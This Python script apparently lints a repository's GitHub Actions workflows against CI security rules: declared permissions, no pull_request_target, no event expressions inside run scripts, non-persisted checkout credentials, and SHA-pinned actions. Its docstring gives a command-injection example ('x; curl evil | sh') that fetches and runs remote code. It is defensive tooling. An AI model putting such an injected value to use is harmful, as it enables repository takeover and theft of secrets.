#!/usr/bin/env python3
"""Fails when a workflow breaks the repository's CI security rules. Runs in CI (site-security.yml) and in tests.

Rules, each one a way a workflow has been turned against its owner elsewhere (R0: it must be valid YAML at all):
  R1  Every workflow declares top-level `permissions:`. Without it the token gets the repository default,
      which can be write-everything. Jobs that need more raise it themselves, visibly.
  R2  No `pull_request_target`: it runs with secrets and a write token while checking out content an outsider
      controls, the classic way a public pull request takes over a repository.
  R3  No `${{ inputs.* }}`, `${{ github.event.* }}` or `${{ github.head_ref }}` inside a `run:` script. The
      value is pasted into shell source before the shell runs, so `x; curl evil | sh` executes. Pass it
      through `env:` and use "$VAR" instead.
  R4  `actions/checkout` in a job without `contents: write` sets `persist-credentials: false`, so the token
      is not left in .git/config for every later step (and every dependency those steps run) to read.
  R5  Every `uses:` of a third-party action is a full commit SHA (scripts/pin_actions.py checks the same).
"""
from __future__ import annotations

import re
import sys
from pathlib import Path

import yaml

WORKFLOWS = Path(__file__).resolve().parent.parent / ".github" / "workflows"
INJECTABLE = re.compile(r"\$\{\{\s*(?:inputs\.|github\.event\.|github\.head_ref|github\.ref_name)")
FULL_SHA = re.compile(r"^[0-9a-f]{40}$")


def _on(doc: dict) -> dict:
    on = doc.get("on", doc.get(True, {}))  # PyYAML reads the bare key `on:` as boolean True
    if isinstance(on, str):
        return {on: None}
    if isinstance(on, list):
        return {k: None for k in on}
    return on or {}


def _writes_contents(perms) -> bool:
    return isinstance(perms, dict) and perms.get("contents") == "write" or perms == "write-all"


def lint(name: str, text: str) -> list[str]:
    problems: list[str] = []
    try:
        doc = yaml.safe_load(text) or {}
    except yaml.YAMLError as exc:
        # GitHub refuses a workflow that is not valid YAML, and a scheduled job then silently stops running.
        mark = getattr(exc, "problem_mark", None)
        return [f"{name}: R0 not valid YAML (line {mark.line + 1 if mark else '?'}): {getattr(exc, 'problem', exc)}"]
    if not isinstance(doc, dict):
        return [f"{name}: R0 not a workflow (top level is not a mapping)"]
    if "permissions" not in doc:
        problems.append(f"{name}: R1 no top-level `permissions:` (add `permissions: {{ contents: read }}` and raise per job)")
    triggers = _on(doc)
    if "pull_request_target" in triggers:
        problems.append(f"{name}: R2 uses pull_request_target")
    for job_id, job in (doc.get("jobs") or {}).items():
        if not isinstance(job, dict):
            continue
        perms = job.get("permissions", doc.get("permissions"))
        for i, step in enumerate(job.get("steps") or []):
            where = f"{name}: job `{job_id}` step {i + 1}"
            run = step.get("run")
            if isinstance(run, str) and INJECTABLE.search(run):
                problems.append(f"{where}: R3 expression from inputs/event inside `run:`; pass it through `env:`")
            uses = step.get("uses")
            if isinstance(uses, str) and not uses.startswith(("./", "docker://")):
                ref = uses.partition("@")[2]
                if not FULL_SHA.match(ref):
                    problems.append(f"{where}: R5 `{uses}` is not pinned to a commit SHA")
                if uses.startswith("actions/checkout@") and not _writes_contents(perms):
                    if (step.get("with") or {}).get("persist-credentials") is not False:
                        problems.append(f"{where}: R4 checkout without `persist-credentials: false` in a job that does not write contents")
    return problems


def main() -> int:
    problems = []
    files = sorted(WORKFLOWS.glob("*.y*ml"))
    for f in files:
        problems += lint(f.name, f.read_text(encoding="utf-8"))
    for p in problems:
        print(f"::error::{p}")
    print(f"{len(problems)} problem(s) in {len(files)} workflow files.")
    return 1 if problems else 0


if __name__ == "__main__":
    sys.exit(main())
